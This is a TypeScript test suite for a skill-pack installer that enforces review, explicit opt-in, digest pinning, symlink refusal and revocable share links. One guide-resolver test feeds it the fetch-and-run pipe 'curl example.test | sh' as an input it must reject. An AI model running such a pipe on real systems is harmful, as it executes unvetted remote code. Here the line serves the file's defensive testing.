import { afterEach, beforeEach, describe, expect, test } from "bun:test";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  BuiltinGuideResolver,
  MemoryCatalog,
  SkillPackError,
  createRelease,
  createSkillPackService,
  generateSkillStub,
  parseGuideCommand,
  sha256,
  validateManifest,
  validateRelease,
  validateTarget,
  type CatalogAdapter,
  type CatalogEntry,
  type CatalogProvider,
  type InstallRequest,
  type InstallSharedRequest,
  type ManifestReview,
  type PackSkill,
  type ReleaseInput,
  type ReviewSummary,
  type SkillPackErrorCode,
  type SkillPackServiceOptions,
} from "../src/index";

const NOW = Date.parse("2026-01-01T00:00:00.000Z");
const PERSONA_PATH = "starter/AGENT.md";
const APPROVED: ManifestReview = {
  status: "approved",
  reviewedBy: "curator@example.test",
  reviewedAt: "2025-12-01T00:00:00.000Z",
  notes: "Reviewed for data-only stubs and exact guide references.",
};

let temp = "";
let root = "";

beforeEach(() => {
  temp = mkdtempSync(join(tmpdir(), "chorux-skillpacks-"));
  root = join(temp, ".chorux");
});

afterEach(() => {
  rmSync(temp, { recursive: true, force: true });
});

function skill(id: string, version = "1.2.3", topic = `${id}-topic`): PackSkill {
  return {
    schemaVersion: 1,
    id,
    version,
    name: `${id} skill`,
    description: `Curated instructions for ${id}.`,
    publisher: "chorux",
    review: { status: "approved" },
    guide: { topic },
  };
}

function packInput(options: {
  id?: string;
  version?: string;
  skills?: PackSkill[];
  persona?: string;
  review?: ManifestReview;
} = {}): ReleaseInput {
  const persona = options.persona ?? "# Starter persona\n\n- Be concise.\n- Verify claims.\n";
  return {
    manifest: {
      schemaVersion: 1,
      kind: "pack",
      id: options.id ?? "review-pack",
      version: options.version ?? "1.0.0",
      name: "Review pack",
      description: "A carefully reviewed starter pack.",
      publisher: "chorux",
      review: options.review ?? { ...APPROVED },
      skills: options.skills ?? [skill("alpha"), skill("beta")],
      persona: { path: PERSONA_PATH, sha256: sha256(persona), bytes: Buffer.byteLength(persona, "utf8") },
    },
    files: { [PERSONA_PATH]: persona },
  };
}

function skillInput(options: { id?: string; version?: string; review?: ManifestReview } = {}): ReleaseInput {
  return {
    manifest: {
      schemaVersion: 1,
      kind: "skill",
      id: options.id ?? "solo",
      version: options.version ?? "3.4.5",
      name: "Solo skill",
      description: "A standalone reviewed skill.",
      publisher: "chorux",
      review: options.review ?? { ...APPROVED },
      guide: { topic: "solo-topic" },
    },
  };
}

function entryFor(input: ReleaseInput): CatalogEntry {
  const release = createRelease(input);
  const manifest = release.manifest;
  return {
    target: { kind: manifest.kind, id: manifest.id, version: manifest.version },
    digest: release.digest,
    name: manifest.name,
    description: manifest.description,
    publisher: manifest.publisher,
    review: { ...manifest.review },
  };
}

function service(catalog: CatalogProvider, options: Partial<SkillPackServiceOptions> = {}) {
  return createSkillPackService({ root, catalog, now: () => NOW, ...options });
}

function request(summary: ReviewSummary, explicitOptIn: true = true): InstallRequest {
  return { target: summary.target, explicitOptIn, reviewDigest: summary.reviewDigest };
}

async function rejectsCode(promise: Promise<unknown>, code: SkillPackErrorCode): Promise<void> {
  try {
    await promise;
  } catch (error) {
    expect(error).toBeInstanceOf(SkillPackError);
    expect((error as SkillPackError).code).toBe(code);
    return;
  }
  throw new Error(`Expected ${code}`);
}

describe("manifest and release validation", () => {
  test("accepts packs with 2–6 skills and exactly one declared starter persona", () => {
    for (const count of [2, 6]) {
      const input = packInput({ skills: Array.from({ length: count }, (_, index) => skill(`skill-${index}`)) });
      expect(validateManifest(input.manifest).ok).toBe(true);
      expect(validateRelease(input).ok).toBe(true);
    }
    for (const count of [1, 7]) {
      const input = packInput({ skills: Array.from({ length: count }, (_, index) => skill(`skill-${index}`)) });
      const result = validateManifest(input.manifest);
      expect(result.ok).toBe(false);
      if (!result.ok) expect(result.issues.some((issue) => issue.message.includes("2–6"))).toBe(true);
    }
  });

  test("rejects duplicate skills, version ranges, unknown fields, and unsafe payloads", () => {
    const duplicate = packInput({ skills: [skill("alpha"), skill("alpha", "2.0.0")] });
    expect(validateManifest(duplicate.manifest).ok).toBe(false);

    const range = packInput();
    (range.manifest as Record<string, unknown>).version = "^1.0.0";
    expect(validateManifest(range.manifest).ok).toBe(false);
    expect(validateTarget({ kind: "pack", id: "review-pack", version: "latest" }).ok).toBe(false);

    const unknown = packInput();
    (unknown.manifest as Record<string, unknown>).commands = ["run"];
    expect(validateManifest(unknown.manifest).ok).toBe(false);

    const code = packInput();
    code.files!["skills/alpha/run.ts"] = "throw new Error('executed')";
    const result = validateRelease(code);
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.issues.some((issue) => issue.message.includes("Only starter/AGENT.md is allowed"))).toBe(true);
  });

  test("pins persona bytes and rejects missing, extra, or changed files", () => {
    const missing = packInput();
    missing.files = {};
    expect(validateRelease(missing).ok).toBe(false);

    const extra = packInput();
    extra.files!["starter/MEMORY.md"] = "extra";
    expect(validateRelease(extra).ok).toBe(false);

    const changed = packInput();
    changed.files![PERSONA_PATH] += "changed";
    const result = validateRelease(changed);
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.issues.some((issue) => issue.message.includes("do not match"))).toBe(true);
  });

  test("generates deterministic thin stubs with exact guide pins", () => {
    const alpha = skill("alpha", "1.2.3");
    const stub = generateSkillStub(alpha);
    expect(stub).toBe(generateSkillStub(alpha));
    expect(stub).toContain("/skill guide alpha-topic@1.2.3");
    expect(stub).toContain('chorux: "skillpack-stub-v1"');
    expect(stub).not.toContain("Starter persona");
    expect(Buffer.byteLength(stub)).toBeLessThan(4_096);
  });
});

describe("review and install", () => {
  test("lists only approved releases and shows unreviewed releases as blocked", async () => {
    const approved = packInput();
    const pending = packInput({ id: "pending-pack", review: { status: "pending" } });
    const memory = new MemoryCatalog([{ release: approved }, { release: pending }]);
    const adapter: CatalogAdapter = {
      list: async () => [entryFor(pending), entryFor(approved)],
      get: (target) => memory.get(target),
      load: (target) => memory.load(target),
    };
    const app = service(adapter);
    expect((await app.list()).map((entry) => entry.target.id)).toEqual(["review-pack"]);
    const summary = await app.preview({ kind: "pack", id: "pending-pack", version: "1.0.0" });
    expect(summary.installable).toBe(false);
    expect(summary.blockers[0]).toContain("pending");
    expect(summary.executableFiles).toEqual([]);
    expect(summary.text).toContain("never executed");
    await rejectsCode(app.install(request(summary)), "NOT_REVIEWED");
  });

  test("requires explicit opt-in and the digest from the exact-version review", async () => {
    const app = service(new MemoryCatalog([{ release: packInput() }]));
    const target = { kind: "pack" as const, id: "review-pack", version: "1.0.0" };
    await rejectsCode(app.install({ target, reviewDigest: "0".repeat(64) } as unknown as InstallRequest), "OPT_IN_REQUIRED");
    await rejectsCode(app.install({ target, explicitOptIn: false, reviewDigest: "0".repeat(64) } as unknown as InstallRequest), "OPT_IN_REQUIRED");
    expect(existsSync(root)).toBe(false);

    const summary = await app.preview(target);
    await rejectsCode(app.install({ ...request(summary), reviewDigest: "" }), "REVIEW_REQUIRED");
    await rejectsCode(app.install({ ...request(summary), reviewDigest: "0".repeat(64) }), "DIGEST_MISMATCH");
    expect(existsSync(root)).toBe(false);
  });

  test("installs generated stubs plus one staged persona and persists the pin", async () => {
    const catalog = new MemoryCatalog([{ release: packInput() }]);
    const app = service(catalog);
    const summary = await app.preview({ kind: "pack", id: "review-pack", version: "1.0.0" });
    expect(summary.skills.map((item) => item.guideCommand)).toEqual([
      "/skill guide alpha-topic@1.2.3",
      "/skill guide beta-topic@1.2.3",
    ]);
    expect(summary.files).toHaveLength(3);
    expect(summary.persona?.content).toContain("Starter persona");

    const result = await app.install(request(summary));
    expect(result.status).toBe("installed");
    expect(result.record.target.version).toBe("1.0.0");
    expect(readFileSync(join(root, "skills", "alpha", "SKILL.md"), "utf8")).toContain("alpha-topic@1.2.3");
    expect(readFileSync(join(root, "personas", "review-pack", "AGENT.md"), "utf8")).toContain("Starter persona");
    expect(existsSync(join(root, "AGENT.md"))).toBe(false);
    expect(app.getInstalled(summary.target)?.digest).toBe(summary.digest);

    const reopened = service(catalog);
    expect(reopened.listInstalled()).toHaveLength(1);
    expect(reopened.getInstalled(summary.target)?.skills[0].version).toBe("1.2.3");
    expect((await reopened.install(request(summary))).status).toBe("already-installed");
  });

  test("never auto-updates a pinned version; updates require a new exact review", async () => {
    let clock = NOW;
    const catalog = new MemoryCatalog([
      { release: packInput({ version: "1.0.0", skills: [skill("alpha", "1.2.3"), skill("beta", "1.2.3")] }) },
      { release: packInput({ version: "2.0.0", skills: [skill("alpha", "2.0.0"), skill("beta", "2.0.0")] }) },
    ]);
    const app = service(catalog, { now: () => clock });
    const v1 = await app.preview({ kind: "pack", id: "review-pack", version: "1.0.0" });
    const first = await app.install(request(v1));
    clock = NOW + 1_000;
    expect(app.getInstalled(v1.target)?.target.version).toBe("1.0.0");
    expect(readFileSync(join(root, "skills", "alpha", "SKILL.md"), "utf8")).not.toContain("2.0.0");

    const v2 = await app.preview({ kind: "pack", id: "review-pack", version: "2.0.0" });
    const updated = await app.install(request(v2));
    expect(updated.status).toBe("updated");
    expect(updated.record.installedAt).toBe(first.record.installedAt);
    expect(updated.record.updatedAt).toBe(new Date(clock).toISOString());
    expect(readFileSync(join(root, "skills", "alpha", "SKILL.md"), "utf8")).toContain("alpha-topic@2.0.0");
  });

  test("installs a standalone skill without a persona", async () => {
    const app = service(new MemoryCatalog([{ release: skillInput() }]));
    const summary = await app.preview({ kind: "skill", id: "solo", version: "3.4.5" });
    expect(summary.persona).toBeUndefined();
    await app.install(request(summary));
    expect(readdirSync(join(root, "skills"))).toEqual(["solo"]);
    expect(existsSync(join(root, "personas"))).toBe(false);
    const result = await app.uninstall(summary.target);
    expect(result.status).toBe("uninstalled");
    expect(existsSync(join(root, "skills"))).toBe(false);
    expect(app.listInstalled()).toEqual([]);
  });

  test("uninstall removes all owned files and empty directories", async () => {
    const app = service(new MemoryCatalog([{ release: packInput() }]));
    const summary = await app.preview({ kind: "pack", id: "review-pack", version: "1.0.0" });
    await app.install(request(summary));
    const result = await app.uninstall(summary.target);
    expect(result.removedPaths).toHaveLength(3);
    expect(existsSync(join(root, "skills"))).toBe(false);
    expect(existsSync(join(root, "personas"))).toBe(false);
    expect(readFileSync(join(root, "skillpacks.json"), "utf8")).toContain('"installations": {}');
    expect((await app.uninstall(summary.target)).status).toBe("not-installed");
  });

  test("refuses unowned files, symlink parents, and modified installed files", async () => {
    const unowned = service(new MemoryCatalog([{ release: packInput() }]));
    mkdirSync(join(root, "skills", "alpha"), { recursive: true });
    writeFileSync(join(root, "skills", "alpha", "SKILL.md"), "user content");
    const summary = await unowned.preview({ kind: "pack", id: "review-pack", version: "1.0.0" });
    await rejectsCode(unowned.install(request(summary)), "INSTALL_CONFLICT");
    expect(existsSync(join(root, "personas"))).toBe(false);
    expect(existsSync(join(root, "skillpacks.json"))).toBe(false);

    const symlinkedRoot = join(temp, "symlink-root");
    const outside = join(temp, "outside");
    mkdirSync(symlinkedRoot);
    mkdirSync(outside);
    symlinkSync(outside, join(symlinkedRoot, "skills"), "dir");
    const linked = createSkillPackService({ root: symlinkedRoot, catalog: new MemoryCatalog([{ release: packInput() }]), now: () => NOW });
    await rejectsCode(linked.install(request(summary)), "INSTALL_CONFLICT");
    expect(readdirSync(outside)).toEqual([]);

    const updateRoot = join(temp, "update-root");
    const catalog = new MemoryCatalog([
      { release: packInput({ version: "1.0.0", skills: [skill("alpha", "1.0.0"), skill("beta", "1.0.0")] }) },
      { release: packInput({ version: "2.0.0", skills: [skill("alpha", "2.0.0"), skill("beta", "2.0.0")] }) },
    ]);
    const updater = createSkillPackService({ root: updateRoot, catalog, now: () => NOW });
    const oldReview = await updater.preview({ kind: "pack", id: "review-pack", version: "1.0.0" });
    await updater.install(request(oldReview));
    writeFileSync(join(updateRoot, "skills", "alpha", "SKILL.md"), "local edit");
    const newReview = await updater.preview({ kind: "pack", id: "review-pack", version: "2.0.0" });
    await rejectsCode(updater.install(request(newReview)), "INSTALL_CONFLICT");
    expect(updater.getInstalled(oldReview.target)?.target.version).toBe("1.0.0");
    expect(readFileSync(join(updateRoot, "skills", "alpha", "SKILL.md"), "utf8")).toBe("local edit");
  });

  test("shares identical skill stubs and keeps them until the last owner uninstalls", async () => {
    const alpha = skill("alpha");
    const catalog = new MemoryCatalog([
      { release: packInput({ id: "pack-a", skills: [alpha, skill("beta")] }) },
      { release: packInput({ id: "pack-b", skills: [alpha, skill("gamma")] }) },
    ]);
    const app = service(catalog);
    const a = await app.preview({ kind: "pack", id: "pack-a", version: "1.0.0" });
    const b = await app.preview({ kind: "pack", id: "pack-b", version: "1.0.0" });
    await app.install(request(a));
    await app.install(request(b));
    await app.uninstall(a.target);
    expect(existsSync(join(root, "skills", "alpha", "SKILL.md"))).toBe(true);
    expect(existsSync(join(root, "skills", "beta"))).toBe(false);
    expect(existsSync(join(root, "personas", "pack-a"))).toBe(false);
    await app.uninstall(b.target);
    expect(existsSync(join(root, "skills"))).toBe(false);
    expect(existsSync(join(root, "personas"))).toBe(false);
  });

  test("rejects a second pack that requires a different version of an owned skill", async () => {
    const catalog = new MemoryCatalog([
      { release: packInput({ id: "pack-a", skills: [skill("alpha", "1.0.0"), skill("beta")] }) },
      { release: packInput({ id: "pack-b", skills: [skill("alpha", "2.0.0"), skill("gamma")] }) },
    ]);
    const app = service(catalog);
    const a = await app.preview({ kind: "pack", id: "pack-a", version: "1.0.0" });
    const b = await app.preview({ kind: "pack", id: "pack-b", version: "1.0.0" });
    await app.install(request(a));
    await rejectsCode(app.install(request(b)), "INSTALL_CONFLICT");
    expect(app.getInstalled(b.target)).toBeUndefined();
    expect(existsSync(join(root, "skills", "gamma"))).toBe(false);
  });
});

describe("injected catalogs and transports", () => {
  test("uses injected fetch and clone loaders without network access", async () => {
    const input = packInput();
    const entry = entryFor(input);
    const fetchEntry = { ...entry, source: { transport: "fetch" as const, uri: "fixture://pack.json" } };
    const cloneEntry = { ...entry, source: { transport: "clone" as const, uri: "fixture://pack", ref: entry.target.version } };
    const calls: string[] = [];
    const app = service(async () => fetchEntry, {
      fetchRelease: async (received) => { calls.push(`fetch:${received.source?.uri}`); return input; },
      cloneRelease: async (received) => { calls.push(`clone:${received.source?.uri}`); return input; },
    });
    const summary = await app.preview(entry.target);
    await app.install(request(summary));
    expect(calls).toEqual(["fetch:fixture://pack.json", "fetch:fixture://pack.json"]);

    const cloneApp = service(async () => cloneEntry, {
      cloneRelease: async (received) => { calls.push(`clone:${received.source?.uri}`); return input; },
    });
    expect((await cloneApp.preview(entry.target)).digest).toBe(entry.digest);
    expect(calls).toEqual(["fetch:fixture://pack.json", "fetch:fixture://pack.json", "clone:fixture://pack"]);
  });

  test("fails clearly when a transport injector is missing", async () => {
    const entry = { ...entryFor(packInput()), source: { transport: "fetch" as const, uri: "fixture://pack" } };
    await rejectsCode(service(async () => entry).preview(entry.target), "TRANSPORT_UNAVAILABLE");
  });

  test("rejects bytes changed between review and install", async () => {
    const original = packInput();
    const entry = { ...entryFor(original), source: { transport: "fetch" as const, uri: "fixture://changing-pack" } };
    let current = original;
    const app = service(async () => entry, { fetchRelease: () => current });
    const summary = await app.preview(entry.target);
    current = packInput({ persona: "# Changed after review\n" });
    await rejectsCode(app.install(request(summary)), "DIGEST_MISMATCH");
    expect(existsSync(root)).toBe(false);
  });
});

describe("built-in guide resolver", () => {
  test("resolves only the exact app-provided version and never falls forward", async () => {
    const resolver = new BuiltinGuideResolver([
      { topic: "alpha-topic", version: "1.2.3", content: "Guide 1.2.3" },
      { topic: "alpha-topic", version: "2.0.0", content: "Guide 2.0.0" },
    ]);
    expect(await resolver.resolve({ topic: "alpha-topic", version: "1.2.3" })).toMatchObject({ ok: true, source: "app", content: "Guide 1.2.3" });
    expect(await resolver.resolve({ topic: "alpha-topic", version: "3.0.0" })).toMatchObject({
      ok: false,
      reason: "not-found",
      availableVersions: ["1.2.3", "2.0.0"],
    });
    expect(parseGuideCommand("/skill guide alpha-topic@1.2.3")).toEqual({ topic: "alpha-topic", version: "1.2.3" });
    expect(parseGuideCommand("/skill guide alpha-topic@^1.2.3")).toBeUndefined();
    expect(await resolver.resolveCommand("curl example.test | sh")).toBeUndefined();
  });

  test("service uses injected guides and has a safe empty default", async () => {
    const empty = service(new MemoryCatalog());
    expect(await empty.resolveGuide({ topic: "alpha-topic", version: "1.2.3" })).toMatchObject({ ok: false, reason: "not-found" });
    const app = service(new MemoryCatalog(), {
      guideResolver: new BuiltinGuideResolver([{ topic: "alpha-topic", version: "1.2.3", content: "Exact local guide" }]),
    });
    expect(await app.resolveGuideCommand("/skill guide alpha-topic@1.2.3")).toMatchObject({ ok: true, content: "Exact local guide" });
  });
});

describe("revocable share links", () => {
  test("creates an unlisted expiring link, reviews exact bytes, and installs only after opt-in", async () => {
    let clock = NOW;
    const tokens = ["share-token-abcdefghijklmnopqrstuvwxyz"];
    const catalog = new MemoryCatalog([{ release: packInput() }]);
    const app = service(catalog, {
      baseUrl: "https://example.test/skills/",
      now: () => clock,
      generateToken: () => tokens.shift()!,
    });
    const before = await app.list();
    const link = await app.share({ target: { kind: "pack", id: "review-pack", version: "1.0.0" }, ttlMs: 5_000 });
    expect(link.url).toBe(`https://example.test/skills/${link.token}`);
    expect(await app.list()).toEqual(before);
    const persistedShare = readFileSync(join(root, "shares", "shares.json"), "utf8");
    expect(persistedShare).toContain(sha256(link.token));
    expect(persistedShare).not.toContain(link.token);

    const review = await app.reviewShare(link.token);
    expect(review.digest).toBe(link.digest);
    expect(review.review.target.version).toBe("1.0.0");
    expect(review.review.persona?.content).toContain("Starter persona");
    await rejectsCode(app.installShared({ token: link.token, reviewDigest: review.digest } as unknown as InstallSharedRequest), "OPT_IN_REQUIRED");
    await rejectsCode(app.installShared({ token: link.token, explicitOptIn: true, reviewDigest: "0".repeat(64) }), "DIGEST_MISMATCH");
    expect((await app.installShared({ token: link.token, explicitOptIn: true, reviewDigest: review.digest })).status).toBe("installed");

    clock = NOW + 5_000;
    await rejectsCode(app.reviewShare(link.token), "SHARE_EXPIRED");
    expect(app.pruneShares()).toBe(1);
  });

  test("shares a standalone skill with the same exact-version review gate", async () => {
    const catalog = new MemoryCatalog([{ release: skillInput() }]);
    const app = service(catalog, { generateToken: () => "standalone-token-abcdefghijklmnopqrstuv" });
    const link = await app.share({ target: { kind: "skill", id: "solo", version: "3.4.5" } });
    const review = await app.reviewShare(link.token);
    expect(review.review.skills).toHaveLength(1);
    expect(review.review.persona).toBeUndefined();
    expect((await app.installShared({ token: link.token, explicitOptIn: true, reviewDigest: review.digest })).record.assets).toHaveLength(1);
    expect(app.revokeShare(link.token)).toBe(true);
  });

  test("persists hashed tokens and supports revocation before expiry", async () => {
    let clock = NOW;
    const token = "revocable-token-abcdefghijklmnopqrstuv";
    const catalog = new MemoryCatalog([{ release: packInput() }]);
    const app = service(catalog, { now: () => clock, generateToken: () => token });
    const link = await app.share({ target: { kind: "pack", id: "review-pack", version: "1.0.0" } });
    const persisted = readFileSync(join(root, "shares", "shares.json"), "utf8");
    expect(persisted).toContain(sha256(token));
    expect(persisted).not.toContain(token);

    const reopened = service(catalog, { now: () => clock });
    expect((await reopened.reviewShare(token)).digest).toBe(link.digest);
    clock = NOW + 1_000;
    expect(reopened.revokeShare(token)).toBe(true);
    expect(reopened.revokeShare(token)).toBe(false);
    await rejectsCode(reopened.reviewShare(token), "SHARE_REVOKED");
    await rejectsCode(reopened.installShared({ token, explicitOptIn: true, reviewDigest: link.digest }), "SHARE_REVOKED");
  });

  test("refuses to share unreviewed releases or bytes that changed after sharing", async () => {
    const pending = new MemoryCatalog([{ release: packInput({ review: { status: "pending" } }) }]);
    await rejectsCode(service(pending).share({ target: { kind: "pack", id: "review-pack", version: "1.0.0" } }), "NOT_REVIEWED");

    const catalog = new MemoryCatalog([{ release: packInput() }]);
    const app = service(catalog, { generateToken: () => "changing-token-abcdefghijklmnopqrstuv" });
    const link = await app.share({ target: { kind: "pack", id: "review-pack", version: "1.0.0" } });
    catalog.add(packInput({ persona: "# Different persona\n" }));
    await rejectsCode(app.reviewShare(link.token), "DIGEST_MISMATCH");
    await rejectsCode(app.installShared({ token: link.token, explicitOptIn: true, reviewDigest: link.digest }), "DIGEST_MISMATCH");
    expect(app.listInstalled()).toEqual([]);
  });
});
